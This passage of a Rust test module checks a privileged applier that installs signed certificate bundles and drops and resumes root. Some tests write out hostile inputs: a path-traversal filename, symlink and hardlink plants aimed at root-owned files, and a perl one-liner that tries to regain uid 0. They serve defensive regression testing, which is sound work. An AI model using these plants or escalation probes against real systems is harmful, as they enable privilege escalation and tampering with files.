        assert_eq!(mode(&d.join("service.crt")), 0o644);
        assert_eq!(mode(&d), 0o755);
        // A half pair is refused.
        let mut half = Payloads::new();
        half.insert("svc-addon-a-b.crt".into(), b"C".to_vec());
        assert!(install_addon_leaves(&half, &pki).is_err());
        assert!(!pki.join("services/addon-a-b").exists());
        // Malformed names are refused and nothing is installed for them.
        for bad in ["svc-addon-Bad.crt", "svc-addon-a_b-w.crt", "svc-addon-../x.crt", "svc-addon-a-.key"] {
            let mut p = Payloads::new();
            p.insert(bad.into(), b"X".to_vec());
            assert!(install_addon_leaves(&p, &pki).is_err(), "{bad}");
        }
        assert!(!dir.join("x").exists() && !pki.join("x").exists());
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// The Mac's verifier accepts a bundle carrying the leaf kinds, signed
    /// the way the controller signs. This is a 0.6.30 bundle: no `svc-tei`
    /// (the controller stopped issuing it; i1182a).
    #[test]
    fn a_bundle_carrying_door_leaves_verifies() {
        let f = fixture("leaves");
        let ca = ca_of(&f);
        ca.ensure_signing_key().unwrap();
        std::fs::copy(ca.signing_pub_path(), f.dir.join("pki/signing.pub")).unwrap();
        for k in ["svc-vllm", "svc-llamacpp", "svc-ollama", "svc-reranker"] {
            stage_file(&f, &format!("{k}.crt"), "c");
            stage_file(&f, &format!("{k}.key"), "k");
        }
        sign_stage(&f, &ca.signing_key_path());
        assert!(verify(&f).is_ok(), "{:?}", verify(&f));
    }

    /// i1182a (expand then contract): a bundle from a 0.6.29 controller still
    /// carries `svc-tei.crt`/`.key`; a 0.6.30 verifier must accept it, so the
    /// rolling upgrade never refuses a bundle whole (exit 76 on an unknown
    /// kind). Dropped in 0.6.31.
    #[test]
    fn a_bundle_from_0_6_29_carrying_svc_tei_still_verifies() {
        let f = fixture("leaves-tei");
        let ca = ca_of(&f);
        ca.ensure_signing_key().unwrap();
        std::fs::copy(ca.signing_pub_path(), f.dir.join("pki/signing.pub")).unwrap();
        stage_file(&f, "svc-vllm.crt", "c");
        stage_file(&f, "svc-vllm.key", "k");
        stage_file(&f, "svc-tei.crt", "c");
        stage_file(&f, "svc-tei.key", "k");
        sign_stage(&f, &ca.signing_key_path());
        assert!(verify(&f).is_ok(), "{:?}", verify(&f));
    }

    #[test]
    fn der_fingerprint_of_a_pem() {
        // The base64 body ("test") decodes and hashes to the known SHA-256
        // vector, as lowercase hex: this is the `--ca-sha256` pin format, so
        // it is checked against a literal, not against the same expression.
        let pem = b"-----BEGIN CERTIFICATE-----\ndGVzdA==\n-----END CERTIFICATE-----\n";
        assert_eq!(
            cert_der_sha256(pem).unwrap(),
            "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"
        );
    }
}

#[cfg(test)]
mod user_writes_tests {
    //! H2: the Mac root applier
    //! writes the user's tree as the user, decides from the verified bytes
    //! only, and writes root paths only with root resumed, into directories
    //! nobody else can write.
    //!
    //! Tests named `root_only_*` need a real root: the CI root step runs
    //! exactly that filter in the Rust container with `--user 0` and
    //! `NOO_REQUIRE_ROOT_TESTS=1`, which turns their skip into a failure.
    use super::*;
    use std::os::unix::fs::{MetadataExt, PermissionsExt};

    /// Root, or a skip — and under `NOO_REQUIRE_ROOT_TESTS` a skip is a
    /// failure: the step that exists to run these must not go green
    /// having run none of them.
    fn require_root(name: &str) -> bool {
        if unsafe { libc::geteuid() } == 0 {
            return true;
        }
        assert!(
            std::env::var_os("NOO_REQUIRE_ROOT_TESTS").is_none(),
            "{name} needs root, and NOO_REQUIRE_ROOT_TESTS is set: the root test step is not running as root, \
             so the root behaviour went untested"
        );
        eprintln!("{name}: not root — skipping (the CI root step runs it with NOO_REQUIRE_ROOT_TESTS=1)");
        false
    }

    fn scratch(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!(
            "noo-h2-{name}-{}-{}",
            std::process::id(),
            std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos()
        ));
        std::fs::create_dir_all(&d).unwrap();
        std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o755)).unwrap();
        d
    }

    /// The case an own-process run of this test binary executes, and its one
    /// argument (a path the parent set up).
    const CASE_ENV: &str = "NOO_TEST_OWN_PROCESS_CASE";
    const ARG_ENV: &str = "NOO_TEST_OWN_PROCESS_ARG";
    /// The line an own-process case prints, so a binary that ignored the
    /// case (and ran zero tests, exit 0) is never read as a pass.
    const RAN: &str = "own-process case ran: ";

    /// How many threads this process has (`/proc/self/status`), when known.
    fn thread_count() -> Option<usize> {
        std::fs::read_to_string("/proc/self/status").ok()?
            .lines().find_map(|l| l.strip_prefix("Threads:"))?.trim().parse().ok()
    }

    /// Before `main`, so before libtest starts any thread: when this test
    /// binary was started for a case, run it in this whole, single-threaded
    /// process and exit with its code. The cases lower the process's uid,
    /// which is process-wide, so they must never run in the test runner;
    /// and they used to `fork()` from it, where a child can copy a lock
    /// another test thread holds (allocator, environment, getpwnam) and
    /// block forever: batch run 2026-11-04, 35 min. libtest runs a test on a
    /// thread of its own even with `--test-threads=1`, so a re-exec'd TEST
    /// is not single-threaded; this constructor is.
    #[cfg(target_os = "linux")]
    #[used]
    #[link_section = ".init_array"]
    static OWN_PROCESS_CASE: extern "C" fn() = own_process_case;

    #[cfg(target_os = "linux")]
    extern "C" fn own_process_case() {
        let Ok(case) = std::env::var(CASE_ENV) else { return };
        let arg = std::env::var(ARG_ENV).unwrap_or_default();
        let code = match thread_count() {
            Some(1) => run_case(&case, Path::new(&arg)),
            n => {
                eprintln!("own-process case {case}: {n:?} threads before main");
                98
            }
        };
        eprintln!("{RAN}{case}");
        unsafe { libc::_exit(code) }
    }

    /// The bodies an own-process run executes, by name; each returns 0 or the
    /// step it failed at.
    fn run_case(case: &str, arg: &Path) -> i32 {
        match case {
            "probe" => match thread_count() { Some(1) => 7, _ => 97 },
            "dropped_poll" => case_dropped_poll(arg),
            "lowered_child" => case_lowered_child(),
            "cadence" => case_cadence(arg),
            _ => 96,
        }
    }

    /// Run `case` in a fresh process of this test binary (see
    /// [`own_process_case`]) and return its exit code. Waits at most 120 s,
    /// then kills it and fails; requires the case's [`RAN`] line.
    fn in_own_process(case: &str, arg: &Path) -> i32 {
        let out = std::env::temp_dir().join(format!("noo-own-process-{case}-{}.log", std::process::id()));
        let log = std::fs::File::create(&out).unwrap();
        let mut child = Command::new(std::env::current_exe().unwrap())
            // Should the constructor not run the case, libtest runs nothing.
            .args(["--exact", "no-such-test-own-process-case"])
            .env(CASE_ENV, case)
            .env(ARG_ENV, arg)
            .stdout(log.try_clone().unwrap())
            .stderr(log)
            .spawn()
            .expect("start the test binary for the case");
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(120);
        let status = loop {
            if let Some(st) = child.try_wait().unwrap() {
                break st;
            }
            if std::time::Instant::now() > deadline {
                let _ = child.kill();
                let _ = child.wait();
                let text = std::fs::read_to_string(&out).unwrap_or_default();
                let _ = std::fs::remove_file(&out);
                panic!("own-process case {case} did not finish in 120 s and was killed:\n{text}");
            }
            std::thread::sleep(std::time::Duration::from_millis(50));
        };
        let text = std::fs::read_to_string(&out).unwrap_or_default();
        let _ = std::fs::remove_file(&out);
        assert!(text.contains(&format!("{RAN}{case}")), "own-process case {case} never ran ({status}):\n{text}");
        status.code().unwrap_or_else(|| panic!("own-process case {case} was killed ({status}):\n{text}"))
    }

    /// The before-main case hook is test-only: the shipped `noo` never runs
    /// a case (privileged code) because an environment variable is set. Every
    /// link section, and every use of the case variable, sits inside this
    /// `#[cfg(test)]` module.
    #[test]
    fn the_case_constructor_exists_only_in_this_test_module() {
        let src = include_str!("node_fetch.rs");
        let module = crate::test_src::fn_body(src, "#[cfg(test)]\nmod user_writes_tests \u{7b}");
        let start = src.find(module).expect("the module slice is part of the file");
        let end = start + module.len();
        for needle in [concat!("#[link_", "section"), concat!("NOO_TEST_OWN_", "PROCESS_CASE")] {
            let hits: Vec<usize> = src.match_indices(needle).map(|(i, _)| i).collect();
            assert!(!hits.is_empty(), "{needle} not found: the guard reads the wrong file");
            assert!(hits.iter().all(|&i| start < i && i < end), "{needle} appears outside the #[cfg(test)] module");
        }
    }

    /// A case runs before main, alone on one thread, and its exit code comes
    /// back (the mutant without the constructor runs nothing and fails here).
    #[cfg(target_os = "linux")]
    #[test]
    fn an_own_process_case_runs_single_threaded_before_main() {
        assert_eq!(in_own_process("probe", Path::new("")), 7, "97 = more than one thread; 98 = threads before main");
    }

    /// Lowered, root's file cannot be written; a root scope can; lowered again after.
    fn case_dropped_poll(victim: &Path) -> i32 {
        if privs::drop_to("nobody").is_err() { return 10; }
        if std::fs::write(victim, "user's").is_ok() { return 11; }
        {
            let _r = privs::root();
            if std::fs::write(victim, "root again").is_err() { return 12; }
        }
        if std::fs::write(victim, "user's").is_ok() { return 13; }
        0
    }

    /// A plain spawn while lowered keeps real uid 0; `lowered_output` does not.
    fn case_lowered_child() -> i32 {
        if privs::drop_to("nobody").is_err() { return 10; }
        // The control: a plain spawn while lowered keeps real uid 0 —
        // the hole. If this does not show it, the probe proves nothing.
        let Ok(plain) = Command::new("/bin/cat").arg("/proc/self/status").output() else { return 11 };
        let (uids, _) = child_creds(&plain);
        if uids.len() != 3 || uids[0] != 0 { return 12; }
        let Ok(out) = lowered_output(Command::new("/bin/cat").arg("/proc/self/status")) else { return 13 };
        let (uids, cap) = child_creds(&out);
        if uids.len() != 3 || uids.contains(&0) { return 14; }
        if cap.is_empty() || cap.chars().any(|c| c != '0') { return 15; }
        // And try it: perl's `$< = 0` is setreuid(0, …).
        if Path::new("/usr/bin/perl").is_file() {
            let Ok(o) = lowered_output(Command::new("/usr/bin/perl").args(["-e", "$< = 0; $> = 0; exit(($< == 0 || $> == 0) ? 42 : 0)"])) else { return 16 };
            if o.status.code() != Some(0) { return 17; }
        }
        0
    }

    /// The lowered poll replaces a root-owned cadence file.
    fn case_cadence(p: &Path) -> i32 {
        if privs::drop_to("nobody").is_err() { return 10; }
        if std::fs::write(p, "x").is_ok() { return 11; }
        set_cadence(p, "0\n");
        if std::fs::read_to_string(p).ok().as_deref() != Some("0\n") { return 12; }
        0
    }

    #[test]
    fn root_only_dropped_the_poll_cannot_write_a_root_file_and_root_scopes_can() {
        if !require_root("root_only_dropped_the_poll_cannot_write_a_root_file_and_root_scopes_can") {
            return;
        }
        let d = scratch("victim");
        let victim = d.join("victim");
        std::fs::write(&victim, "root's").unwrap();
        std::fs::set_permissions(&victim, std::fs::Permissions::from_mode(0o644)).unwrap();
        let code = in_own_process("dropped_poll", &victim);
        let _ = std::fs::remove_dir_all(&d);
        assert_eq!(code, 0, "child failed step {code} (11: wrote a root file while lowered; 13: did not lower again after the root scope)");
    }

    /// `(real, effective, saved)` uid and CapEff of a child, from its own
    /// /proc/self/status (Linux: the CI container).
    fn child_creds(out: &std::process::Output) -> (Vec<u32>, String) {
        let text = String::from_utf8_lossy(&out.stdout);
        let uids = text
            .lines()
            .find_map(|l| l.strip_prefix("Uid:"))
            .map(|v| v.split_whitespace().take(3).filter_map(|n| n.parse().ok()).collect())
            .unwrap_or_default();
        let cap = text.lines().find_map(|l| l.strip_prefix("CapEff:")).unwrap_or("").trim().to_string();
        (uids, cap)
    }

    /// H2 third review, L6: a child spawned while merely LOWERED keeps real
    /// uid 0 and can setuid(0) back. `lowered_output` drops it wholly.
    #[test]
    fn root_only_a_lowered_child_cannot_setuid_0() {
        if !require_root("root_only_a_lowered_child_cannot_setuid_0") {
            return;
        }
        let code = in_own_process("lowered_child", Path::new(""));
        assert_eq!(code, 0, "child failed step {code} (12: the control did not show real uid 0; 14/15: the lowered child kept a root uid or a capability; 17: it regained root)");
    }

    /// H2 third review, M3: the state dir stays root's; only its working
    /// subdirectories are the user's, and a non-directory at `spool` — a
    /// regular file, or a hardlink to a root file — is refused, not chowned.
    #[test]
    fn root_only_a_file_or_hardlink_at_spool_is_refused_not_chowned() {
        if !require_root("root_only_a_file_or_hardlink_at_spool_is_refused_not_chowned") {
            return;
        }
        let d = scratch("spool");
        let victim = d.join("root-secret");
        std::fs::write(&victim, "root's").unwrap();
        std::fs::set_permissions(&victim, std::fs::Permissions::from_mode(0o600)).unwrap();
        let nobody = 65534;
        for plant in ["hardlink", "file", "symlink"] {
            let state = d.join(format!("state-{plant}"));
            std::fs::create_dir_all(&state).unwrap();
            // As an older applier left it: the state dir itself the user's.
            std::os::unix::fs::chown(&state, Some(nobody), Some(nobody)).unwrap();
            match plant {
                "hardlink" => std::fs::hard_link(&victim, state.join("spool")).unwrap(),
                "file" => std::fs::write(state.join("spool"), "x").unwrap(),
                _ => std::os::unix::fs::symlink(&d, state.join("spool")).unwrap(),
            }
            let e = claim_agent_dirs(&state, nobody, nobody, true).expect_err(plant);
            assert!(e.contains("not a plain directory"), "{plant}: {e}");
            let v = std::fs::metadata(&victim).unwrap();
            assert_eq!((v.uid(), v.gid()), (0, 0), "{plant}: the root file was handed to the user");
            assert_eq!(std::fs::metadata(&d).unwrap().uid(), 0, "{plant}: the symlink target was chowned");
            let s = std::fs::metadata(&state).unwrap();
            assert_eq!((s.uid(), s.mode() & 0o777), (0, 0o755), "{plant}: the state dir is not root's again");
        }
        // The floor: real directories are the user's, the state dir root's.
        let state = d.join("state-ok");
        claim_agent_dirs(&state, nobody, nobody, true).unwrap();
        assert_eq!(std::fs::metadata(&state).unwrap().uid(), 0);
        for sub in AGENT_OWNED_DIRS {
            assert_eq!(std::fs::metadata(state.join(sub)).unwrap().uid(), nobody, "{sub}");
        }
        let _ = std::fs::remove_dir_all(&d);
    }

    /// The agent writes its held-model seed into `held`, which must be one of
    /// the dirs handed to the Mac agent's user (the root stays root's).
    #[test]
    fn the_held_seed_dir_is_handed_to_the_agent_user() {
        assert!(AGENT_OWNED_DIRS.contains(&"held"), "{AGENT_OWNED_DIRS:?}");
        let go = include_str!("../../../node-agent-go/internal/backendrt/heldstate.go");
        assert!(go.contains("heldStateDir  = \"held\""), "the agent's seed dir and this list name the same dir");
        assert!(go.contains("func heldPath(dir string) string       { return filepath.Join(dir, heldStateDir, heldStateFile) }"));
    }

    /// The new helper is up when its heartbeat is from after the install, lists
    /// the operation, and is one this CLI reads.
    #[test]
    fn the_new_helper_is_up_by_a_heartbeat_that_is_new_and_read() {
        let d = scratch("hostd-up");
        let beat = d.join(crate::spool_read::HEARTBEAT_FILE);
        let long_ago = std::time::UNIX_EPOCH;
        assert_eq!(hostd_came_up(&d, long_ago), Ok(false), "none yet");
        crate::spool_read::put(&beat, r#"{"ops": ["journal-follow"]}"#);
        assert_eq!(hostd_came_up(&d, long_ago), Ok(false), "without the operation");
        crate::spool_read::put(&beat, r#"{"ops": ["harness-start"]}"#);
        assert_eq!(hostd_came_up(&d, long_ago), Ok(true));
        let later = std::time::SystemTime::now() + std::time::Duration::from_secs(60);
        assert_eq!(hostd_came_up(&d, later), Ok(false), "from before the install");
        std::fs::rename(&beat, d.join("target")).unwrap();
        std::os::unix::fs::symlink(d.join("target"), &beat).unwrap();
        assert!(hostd_came_up(&d, long_ago).is_err_and(|why| why.ends_with("is a link, which is not followed")));
        let _ = std::fs::remove_dir_all(&d);
    }

    /// The same refusals without root (the state dir's chown is the only
    /// part that needs it).
    #[test]
    fn a_non_directory_at_spool_is_refused_and_left_alone() {
        let d = scratch("spool-user");
        let (uid, gid) = unsafe { (libc::geteuid(), libc::getegid()) };
        let state = d.join("state");
        std::fs::create_dir_all(&state).unwrap();
        std::fs::write(d.join("other"), "other's").unwrap();
        std::fs::hard_link(d.join("other"), state.join("spool")).unwrap();
        assert!(claim_agent_dirs(&state, uid, gid, false).unwrap_err().contains("not a plain directory"));
        std::fs::remove_file(state.join("spool")).unwrap();
        std::os::unix::fs::symlink(&d, state.join("spool")).unwrap();
        assert!(claim_agent_dirs(&state, uid, gid, false).unwrap_err().contains("not a plain directory"));
        std::fs::remove_file(state.join("spool")).unwrap();
        claim_agent_dirs(&state, uid, gid, false).unwrap();
        assert!(state.join("spool").is_dir() && state.join("logship").is_dir());
        let _ = std::fs::remove_dir_all(&d);
    }

    /// H2 third review, M4, with a real root: a parent that is not root's,
    /// or that is group-writable, is refused; a root 0755 one is written
    /// root:wheel with the mode asked for.
    #[test]
    fn root_only_root_install_writes_only_into_roots_own_directories() {
        if !require_root("root_only_root_install_writes_only_into_roots_own_directories") {
            return;
        }
        let d = scratch("rinst");
        let ok = d.join("ok");
        std::fs::create_dir_all(&ok).unwrap();
        std::fs::set_permissions(&ok, std::fs::Permissions::from_mode(0o755)).unwrap();
        root_install_with(b"bin", &ok.join("noo"), 0o755, &root_dir_trustworthy, true).unwrap();
        let m = std::fs::metadata(ok.join("noo")).unwrap();
        assert_eq!((m.uid(), m.gid(), m.mode() & 0o777), (0, 0, 0o755));
        let users = d.join("users");
        std::fs::create_dir_all(&users).unwrap();
        std::os::unix::fs::chown(&users, Some(65534), Some(65534)).unwrap();
        let e = root_install_with(b"bin", &users.join("noo"), 0o755, &root_dir_trustworthy, true).unwrap_err();
        assert!(e.contains("not root-owned"), "{e}");
        let gw = d.join("groupwritable");
        std::fs::create_dir_all(&gw).unwrap();
        std::fs::set_permissions(&gw, std::fs::Permissions::from_mode(0o775)).unwrap();
        assert!(root_install_with(b"bin", &gw.join("noo"), 0o755, &root_dir_trustworthy, true).is_err());
        assert!(!users.join("noo").exists() && !gw.join("noo").exists());
        let _ = std::fs::remove_dir_all(&d);
    }

    /// The owner check is injected so this runs without root: the test's
    /// own uid stands in for root's.
    #[test]
    fn root_install_refuses_a_foreign_or_group_writable_or_symlinked_parent() {
        let me = unsafe { libc::geteuid() };
        let as_me = |p: &Path| dir_trustworthy_for(p, me);
        let as_someone_else = |p: &Path| dir_trustworthy_for(p, me.wrapping_add(1));
        let d = scratch("rinst-user");
        let ok = d.join("bin");
        std::fs::create_dir_all(&ok).unwrap();
        std::fs::set_permissions(&ok, std::fs::Permissions::from_mode(0o755)).unwrap();
        root_install_with(b"v1", &ok.join("noo"), 0o700, &as_me, false).unwrap();
        assert_eq!(std::fs::read(ok.join("noo")).unwrap(), b"v1");
        assert_eq!(std::fs::metadata(ok.join("noo")).unwrap().mode() & 0o777, 0o700);
        // Not the owner's.
        let e = root_install_with(b"v2", &ok.join("noo"), 0o755, &as_someone_else, false).unwrap_err();
        assert!(e.contains("not root-owned"), "{e}");
        // Group-writable.
        std::fs::set_permissions(&ok, std::fs::Permissions::from_mode(0o775)).unwrap();
        assert!(root_install_with(b"v2", &ok.join("noo"), 0o755, &as_me, false).is_err());
        std::fs::set_permissions(&ok, std::fs::Permissions::from_mode(0o755)).unwrap();
        // A pre-planted symlink as the directory.
        let link = d.join("linkdir");
        std::os::unix::fs::symlink(&ok, &link).unwrap();
        let e = root_install_with(b"v2", &link.join("noo"), 0o755, &as_me, false).unwrap_err();
        assert!(e.contains("not a plain directory"), "{e}");
        // A writable grandparent is refused too: it could swap the parent.
        std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o777)).unwrap();
        assert!(root_install_with(b"v2", &ok.join("noo"), 0o755, &as_me, false).is_err());
        std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o755)).unwrap();
        assert_eq!(std::fs::read(ok.join("noo")).unwrap(), b"v1", "a refused install wrote anyway");
        let _ = std::fs::remove_dir_all(&d);
    }

    /// A symlink planted at the temp name or at the destination is never
    /// written through: the temp is created O_CREAT|O_EXCL|O_NOFOLLOW, and
    /// the rename replaces the link itself.
    #[test]
    fn root_install_never_writes_through_a_planted_symlink() {
        let me = unsafe { libc::geteuid() };
        let as_me = |p: &Path| dir_trustworthy_for(p, me);
        let d = scratch("rinst-link");
        let bin = d.join("bin");
        std::fs::create_dir_all(&bin).unwrap();
        let victim = d.join("victim");
        std::fs::write(&victim, "untouched").unwrap();
        std::os::unix::fs::symlink(&victim, bin.join(".noo.noo-next")).unwrap();
        std::os::unix::fs::symlink(&victim, bin.join("noo")).unwrap();
        root_install_with(b"new", &bin.join("noo"), 0o755, &as_me, false).unwrap();
        assert_eq!(std::fs::read_to_string(&victim).unwrap(), "untouched");
        assert!(!std::fs::symlink_metadata(bin.join("noo")).unwrap().file_type().is_symlink());
        assert_eq!(std::fs::read(bin.join("noo")).unwrap(), b"new");
        let _ = std::fs::remove_dir_all(&d);
    }

    fn payloads(kinds: &[(&str, &str)]) -> Payloads {
        kinds.iter().map(|(k, v)| (k.to_string(), v.as_bytes().to_vec())).collect()
    }

    #[test]
    fn the_branch_is_decided_by_the_verified_payloads() {
        use ApplyBranch::*;
        assert_eq!(apply_branch(&payloads(&[("signing-pub", "k"), ("applier", "x")])), Rollover);
        assert_eq!(apply_branch(&payloads(&[("host-telemetry", "NODE=a")])), HostTelemetry);
        assert_eq!(apply_branch(&payloads(&[("fleet-secrets", "NODE=a")])), FleetSecrets);
        assert_eq!(apply_branch(&payloads(&[("fleet-secrets", "x"), ("agent-env", "NODE_ID=a")])), Full);
        assert_eq!(apply_branch(&payloads(&[("signing-pub", "k"), ("agent-env", "NODE_ID=a")])), Full);
        assert_eq!(
            apply_branch(&payloads(&[("teardown", "host6\npurge-data\n")])),
            Teardown { names: "host6".into(), purge_data: true }
        );
        assert_eq!(
            apply_branch(&payloads(&[("teardown", "host6\n")])),
            Teardown { names: "host6".into(), purge_data: false }
        );
    }

    /// H2 third review, H1: a provisioning bundle, and a user who plants
    /// `files/teardown` (and removes `agent-env`) in the stage directory the
    /// old applier re-read after dropping root. The branch does not move,
    /// because nothing on disk is consulted — and `darwin_apply` no longer
    /// HAS a user stage to re-read.
    #[test]
    fn a_file_planted_in_a_user_stage_cannot_change_the_branch() {
        let verified = payloads(&[("agent-env", "NODE_ID=host6\n"), ("agent-binary", "bin"), ("cli-binary", "cli")]);
        let base = scratch("planted");
        let stage = base.join(format!(".apply-{}/files", std::process::id()));
        std::fs::create_dir_all(&stage).unwrap();
        std::fs::write(stage.join("teardown"), "host6\nfactory\n").unwrap();
        std::fs::write(stage.join("host-telemetry"), "NODE=host6\n").unwrap();
        std::fs::write(stage.join("signing-pub"), "attacker").unwrap();
        assert_eq!(apply_branch(&verified), ApplyBranch::Full);
        let _ = std::fs::remove_dir_all(&base);

        let all = body("darwin_apply");
        assert!(all.contains("match apply_branch(&payloads)"), "darwin_apply no longer branches on the payloads");
        // Everything after root's stage is gone works from memory.
        // (The running binary's own hash, for the re-exec decision, is not
        // a read of the bundle.)
        let f = all[all.find("drop(root_guard)").unwrap()..]
            .replace("current_exe().ok().and_then(|p| std::fs::read(p).ok())", "");
        for stage_read in [".apply-", "files.join(", "std::fs::read(", "read_to_string(", "std::fs::copy("] {
            assert!(!f.contains(stage_read), "darwin_apply reads from disk after verification again: {stage_read}");
        }
    }

    fn src() -> &'static str {
        include_str!("node_fetch.rs")
    }

    /// This file as guards read it (followup 215, `crate::test_src`):
    /// comments blanked, every `#[cfg(test)]` item removed whole.
    fn production_code() -> &'static str {
        static CODE: std::sync::OnceLock<String> = std::sync::OnceLock::new();
        CODE.get_or_init(|| crate::test_src::own_code(src()))
    }

    /// `fn <name>(` through its own closing brace; panics when it is gone.
    fn body(name: &str) -> &'static str {
        crate::test_src::fn_body(production_code(), &format!("fn {name}("))
    }

    /// The source without its `#[cfg(test)]` items, comments blanked.
    fn production() -> String {
        production_code().to_string()
    }

    /// H2 third review, L6: every child of the applier is spawned by `run`
    /// (root, cleared env), `lowered_output` (wholly the user), or one of the
    /// two deliberate root spawns in `node_fetch` (the re-exec and the
    /// teardown finisher). A new `.output()` / `.status()` / `.spawn()`
    /// anywhere else is a child that kept real uid 0 while lowered.
    #[test]
    fn no_child_is_spawned_outside_the_two_doors() {
        let prod = production();
        // An HTTP response's `.status()` is not a process.
        let count = |s: &str| {
            let s = s.replace("resp.status()", "").replace("|r| r.status()", "");
            [".output()", ".status()", ".spawn()"].iter().map(|n| s.matches(n).count()).sum::<usize>()
        };
        let allowed = [("output_text", 0), ("run", 1), ("lowered_output", 2), ("node_fetch", 2)];
        let mut seen = 0;
        for (f, want) in allowed {
            assert_eq!(count(body(f)), want, "spawns in {f}");
            seen += want;
        }
        assert_eq!(count(&prod), seen, "a child is spawned outside run / lowered_output / the two root spawns");
        // `run` gives every root child a cleared environment and a fixed PATH.
        assert!(body("run").contains(r#"env_clear().env("PATH", SAFE_PATH)"#));
        assert!(body("lowered_output").contains(".uid(uid).gid(gid)"));
    }

    /// H2 third review, M2: no bare command name, and nothing run from a
    /// Homebrew prefix as root.
    #[test]
    fn every_command_is_named_by_an_absolute_system_path() {
        let prod = production();
        for bare in [r#"Command::new("openssl")"#, r#"Command::new("launchctl")"#, r#"Command::new("chown")"#,
                     r#"Command::new("id")"#, r#"Command::new("sh")"#, r#"Command::new("sudo")"#, r#"Command::new("env")"#] {
            assert!(!prod.contains(bare), "bare command: {bare}");
        }
        for p in [OPENSSL, LAUNCHCTL, ID, SH, SUDO, ENV] {
            assert!(p.starts_with("/usr/bin/") || p.starts_with("/bin/"), "{p}");
        }
        assert!(!SAFE_PATH.contains("homebrew") && !SAFE_PATH.contains("/usr/local"));
        // tailscale from a user-owned prefix runs lowered, never as root.
        let d = body("darwin_dismantle");
        assert!(d.contains("root_exec_trustworthy(Path::new(ts))") && d.contains("lowered_output(Command::new(ts)"));
        // root runs its own CLI only after the same check.
        let f = body("node_fetch");
        assert!(f.find("root_exec_trustworthy(Path::new(NOO_ROOT_BIN))").unwrap() < f.find("Command::new(NOO_ROOT_BIN)").unwrap());
    }

    #[test]
    fn root_does_not_execute_a_user_owned_binary() {
        let d = scratch("exec");
        std::fs::write(d.join("tailscale"), "#!/bin/sh\n").unwrap();
        if unsafe { libc::geteuid() } != 0 {
            assert!(root_exec_trustworthy(&d.join("tailscale")).is_err(), "a file the user owns passed as root's");
        }
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn the_poll_lowers_before_it_touches_the_users_tree() {
        let f = body("node_fetch");
        assert!(f.find("privs::drop_to(&user)").unwrap() < f.find("let base = PathBuf::from").unwrap());
        assert!(body("run").contains("privs::root()"), "external commands are the root half");
        // The user's files root needs are read lowered, BEFORE root resumes.
        let a = body("darwin_apply");
        let raise = a.find("let root_guard = privs::root()").unwrap();
        assert!(a.find(r#"std::fs::read(base.join("birth.key"))"#).unwrap() < raise);
        assert!(a.find("read_user_anchors(base)").unwrap() < raise);
        assert!(!a.contains(r#"base.join("node-name")"#), "node-name is read under root again");
        assert!(!body("verified_payloads").contains(r#"base.join("birth.key")"#), "root reads the user's birth.key");
        // The hostd heartbeat is polled outside any root scope.
        let h = body("install_hostd");
        let (poll, after) = (h.find("let fresh").unwrap(), h.find("if fresh").unwrap());
        assert!(!h[poll..after].contains("privs::root()"), "the heartbeat is polled as root again");
        // The one root scope before it is the `prev_bytes` block, closed.
        assert_eq!(h[..poll].matches("privs::root()").count(), 1);
        assert!(h[..poll].contains("let prev_bytes = {"));
    }

    #[test]
    fn no_root_chown_or_chmod_reaches_the_users_tree() {
        let f = body("darwin_apply");
        assert!(!f.contains(r#""-R""#), "a recursive chown is back in darwin_apply");
        assert!(!body("agent_secrets_to_files").contains("chown"));
        assert!(!production().contains(r#"lchown(d, uid, gid)"#), "the state dir is chowned to the user again");
        assert!(!production().contains("uid_of("), "the 501 fallback is back");
    }

    #[test]
    fn root_destinations_are_written_from_the_verified_bytes_with_root_resumed() {
        let f = body("darwin_apply");
        for needle in [
            r#"root_install(b, Path::new(&daemon_plist), 0o644)"#,
            r#"root_install(cli, Path::new(NOO_ROOT_BIN), 0o755)"#,
            r#"root_install(b, &dst, 0o644)"#,
            r#"root_install(b, &anchors.join(name), 0o644)"#,
        ] {
            assert!(f.contains(needle), "missing: {needle}");
        }
        let h = body("install_hostd");
        assert!(h.contains("root_install(hostd_bytes, hostd, 0o755)") && h.contains("root_install(p, &prev, 0o755)"));
        assert!(body("root_install").contains("privs::root()"));
        let w = body("write_new_file");
        assert!(w.contains("create_new(true)") && w.contains("O_NOFOLLOW") && w.contains(".mode(mode)"));
        // The verified payloads are read while the stage is root's alone.
        assert!(f.find("verified_payloads(").unwrap() < f.find("drop(root_guard)").unwrap());
    }

    #[test]
    fn root_state_lives_in_roots_directory() {
        let f = body("node_fetch");
        assert!(f.contains("take_reexec_bundle(Path::new(ROOT_STATE_DIR)"));
        assert!(f.contains("leave_reexec_bundle(Path::new(ROOT_STATE_DIR)"));
        assert!(super::ROOT_STATE_DIR.starts_with("/Library/Application Support/noomesh/"));
        // The last-applied hash is root's, not the user's (re-arming).
        assert_eq!(last_bundle_path(Path::new("/Users/u/noomesh"), true), Path::new(ROOT_STATE_DIR).join("last-bundle.sha256"));
        assert!(f.contains("last_bundle_path(&base, as_root)"));
        // The stage is under root's state dir, not the shared temp dir.
        let p = body("private_stage_dir");
        assert!(p.contains("ensure_root_state_dir(Path::new(ROOT_STATE_DIR))"));
        assert!(body("leave_reexec_bundle").contains("ensure_root_state_dir(state)"));
        let e = body("ensure_root_state_dir");
        assert!(e.contains("root_dir_trustworthy(p)") && e.contains("root_dir_trustworthy(state)"));
        // A teardown's purge (a path from the user-writable agent.env) runs
        // after root is dropped again.
        let d = body("darwin_dismantle");
        assert!(d.find("drop(root_guard)").unwrap() < d.find("if purge_data").unwrap());
    }

    // ── verification review of #970 ────────────────────────────────

    /// Item 1: a refusal reaches the controller in the report message, in
    /// the shape `cluster verify` reads; a clean apply's message is unchanged.
    #[test]
    fn a_root_refusal_rides_the_apply_report() {
        let v = "verified-by: signing-key ca-lane: retired";
        assert_eq!(apply_report_msg(v, &[]), format!("applied {v}"));
        assert_eq!(apply_report_msg("", &[]), "applied");
        let m = apply_report_msg(v, &["noo-cli".into(), "noo-hostd".into()]);
        assert_eq!(m, format!("applied {v} {ROOT_REFUSED_TAG} noo-cli,noo-hostd"));
